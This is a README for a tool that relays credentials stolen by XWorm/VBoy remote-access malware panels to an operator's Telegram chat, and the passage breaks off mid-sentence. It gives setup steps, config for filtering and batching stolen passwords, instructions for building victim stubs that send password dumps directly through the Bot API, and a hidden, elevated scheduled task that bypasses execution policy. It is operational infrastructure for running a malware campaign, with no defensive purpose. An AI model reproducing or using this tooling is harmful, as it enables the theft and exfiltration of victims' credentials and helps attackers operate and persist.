# telegram-relay

Relays credentials recovered by XWorm / VBoy panels to a Telegram chat.

The relay runs on the operator machine beside the panel, tails the panel's output
folder, and pushes new credential lines into your chat through the Bot API.
Nothing extra is installed on the victim beyond the stub you build.

```
panel writes file  ->  relay tails it  ->  Bot API  ->  your chat
```

Two delivery paths exist and they are not exclusive:

- **This relay** — needs the panel running and writing to disk, but gives you
  filtering, dedupe, batching and a local log.
- **Builder's native Telegram fields** — sends straight from the stub, works with
  the panel down, but is all-or-nothing and capped by Telegram's rate limits.
  See [Pairing with the builder](#pairing-with-the-builder).

Run both if you want belt and braces.

## Contents

- [Requirements](#requirements)
- [Quick start](#quick-start)
- [Config reference](#config-reference)
- [Usage](#usage)
- [How it behaves](#how-it-behaves)
- [Panel export settings](#panel-export-settings)
- [Pairing with the builder](#pairing-with-the-builder)
- [Running as a task](#running-as-a-task)
- [Uninstall](#uninstall)
- [Troubleshooting](#troubleshooting)
- [Limits](#limits)
- [Security](#security)
- [Files](#files)

## Requirements

| Item | Notes |
|---|---|
| Windows 10 1803+ / Server 2019+ | Older builds lack `curl.exe`; only affects `-AsFile` |
| Windows PowerShell 5.1 | Built in |
| Telegram bot + chat ID | [Create one](https://core.telegram.org/bots#how-do-i-create-a-bot) |
| Admin rights | Only for `install.bat`, which registers an elevated task |
| Panel writing to disk | See [Panel export settings](#panel-export-settings) |

## Quick start

1. **Create the bot.** Message `@BotFather`, run `/newbot`, pick a name, copy the token.
2. **Get the chat ID.** Send `/start` to the bot, or add it to the group and post
   anything. Open `https://api.telegram.org/bot<TOKEN>/getUpdates` and read
   `"chat":{"id":...}`. Private chats are positive; groups are negative, minus included.
3. **Create the config.**
   ```
   copy forwarder.config.example.json forwarder.config.json
   ```
   Fill in `Token` and `ChatId`.
4. **Find the output folder.**
   ```powershell
   .\XWorm-TG-Forwarder.ps1 -Discover
   ```
   Put the result in `WatchPath`, doubling every backslash.
5. **Verify.** A message must land before you continue.
   ```powershell
   .\XWorm-TG-Forwarder.ps1 -SelfTest
   ```
6. **Install.** Run `install.bat` as Administrator. It re-runs the self-test and
   refuses to register the task if delivery fails.

## Config reference

`forwarder.config.json`

| Key | Default | Meaning |
|---|---|---|
| `Token` | — | BotFather token. `bot` prefix optional. Required. |
| `ChatId` | — | Destination chat. Negative for groups. Required. |
| `WatchPath` | — | One path or an array. Folders are tailed recursively. Required. |
| `Preset` | `Creds` | `Creds` keeps credential-shaped lines; `All` sends everything. |
| `FilterRegex` | preset pattern | Overrides `Preset`. .NET regex, case-insensitive. |
| `IntervalSec` | `10` | Seconds between scans. |
| `FlushSec` | `8` | Seconds a batch waits before sending. |
| `MaxMsgPerMin` | `18` | Sliding-window cap. Stay under 20. |
| `MaxBatchChars` | `3400` | Chunk size under Telegram's 4096, split on line breaks. |
| `AsFile` | `false` | Send batches as `.txt` attachments rather than inline text. |

Parameters on the command line override the file. The file is only consulted for
parameters you did not pass.

## Usage

```powershell
.\XWorm-TG-Forwarder.ps1 -SelfTest                        # check bot and chat
.\XWorm-TG-Forwarder.ps1 -Discover                        # locate panel output
.\XWorm-TG-Forwarder.ps1 -WatchPath C:\XWorm\Logs -DryRun # print only
.\XWorm-TG-Forwarder.ps1 -WatchPath C:\XWorm\Logs         # live, foreground
.\XWorm-TG-Forwarder.ps1 -AsFile                          # large dumps as files
.\XWorm-TG-Forwarder.ps1 -Preset All                      # unfiltered
.\XWorm-TG-Forwarder.ps1 -FilterRegex 'pass|ssid|token'   # custom filter
.\XWorm-TG-Forwarder.ps1 -NoBanner -DryRun                # quiet for scripting
```

Stop the scheduled copy before starting a foreground one; the lock file rejects
the second instance.

## How it behaves

- **Incremental reads.** A byte offset per file; only new bytes are read. Files
  that shrink or rotate reset to zero instead of skipping.
- **Persistent dedupe.** Sent lines are hashed into `state\state.json`, so a
  restart does not replay history. Trimmed at 50,000 hashes.
- **Batching.** Lines gather for `FlushSec` or `MaxBatchChars`, then send as one
  message. Content is HTML-escaped inside `<pre>`, so `&` and `<` in passwords
  render correctly.
- **Rate limiting.** Sliding 60-second window. A 429 waits out `retry_after`;
  400 and 403 stop immediately; other failures back off exponentially.
- **Single instance.** PID in `state\forwarder.lock`.
- **Logging.** `forwarder.log`, rotated at 5 MB to `forwarder.log.1`.
- **Atomic state.** Offsets save on every flush and once a minute, so a kill -9
  costs at most the unsent buffer.

## Panel export settings

The relay can only see what the panel writes. Enable saving in the panel before
installing:

- Turn on the panel's log/save-to-disk option for the Recovery or Passwords view.
- Keep the panel's working folder stable — a panel that writes to a temp folder
  that changes per launch will break `WatchPath`.
- Confirm a file actually appears after a client reports in, then point
  `WatchPath` at its folder.

If nothing is written, use the builder's native fields instead.

## Pairing with the builder

In the builder's Telegram block, paste the same token and chat ID and enable it,
and tick `Bot.dll` in the Plugins tab so the module is included in the stub. That
path sends connect notifications and the password dump from the victim directly.

If both paths use one bot, expect 429s at volume — raise `FlushSec` here, or give
each path its own bot.

## Running as a task

`install.bat` registers `XWormTG` at logon, elevated, hidden. Registration
includes `-StartWhenAvailable` and three one-minute restart attempts, so a crash
or missed logon self-heals.

Manual registration, if `schtasks` mangles the quoting:

```powershell
$ps  = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"
$arg = '-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "C:\XWormTG\XWorm-TG-Forwarder.ps1"'
$act = New-ScheduledTaskAction -Execute $ps -Argument $arg
$set = New-ScheduledTaskSettingsSet -StartWhenAvailable -RestartCount 3 -RestartInterval (New-TimeSpan -Minutes 1)
Register-ScheduledTask -TaskName 'XWormTG' -Action $act -Trigger (New-ScheduledTaskTrigger -AtLogOn) -Settings $set -RunLevel Highest -Force
```

## Uninstall

```
uninstall.bat        (as Administrator)
```

Then delete the folder. The token stays valid until revoked in BotFather.

## Troubleshooting

| Symptom | Cause / fix |
|---|---|
| `Bot auth failed` | Wrong token. Re-copy from BotFather, no spaces. |
| `send failed [400]` | Bad chat ID, or the bot was never messaged. Send `/start`, re-pull. |
| `send failed [403]` | Bot removed from group or blocked. Re-add it. |
| `send failed [429]` | Rate limited. Lower `MaxMsgPerMin`, raise `FlushSec`. |
| Nothing arrives, no errors | `WatchPath` wrong, or the panel is not writing. |
| `getUpdates` gives `{"result":[]}` | You have not messaged the bot yet. |
| `getUpdates` gives nothing | Webhook set: `https://api.telegram.org/bot<TOKEN>/deleteWebhook` |
| Task starts and dies | Installed unelevated, so `/rl highest` failed. Reinstall as admin. |
| `running scripts is disabled` | Task action lost `-ExecutionPolicy Bypass`. |
| Duplicates after restart | `state\` deleted. Harmless, dedupe rebuilds. |

## Limits

- Panel output must hit disk. In-memory-only views are invisible here.
- Text only. Screenshots, keylogger archives and clipboard dumps need their own
  route unless they land as `.txt`/`.log` under `WatchPath`.
- One relay per machine. Two on
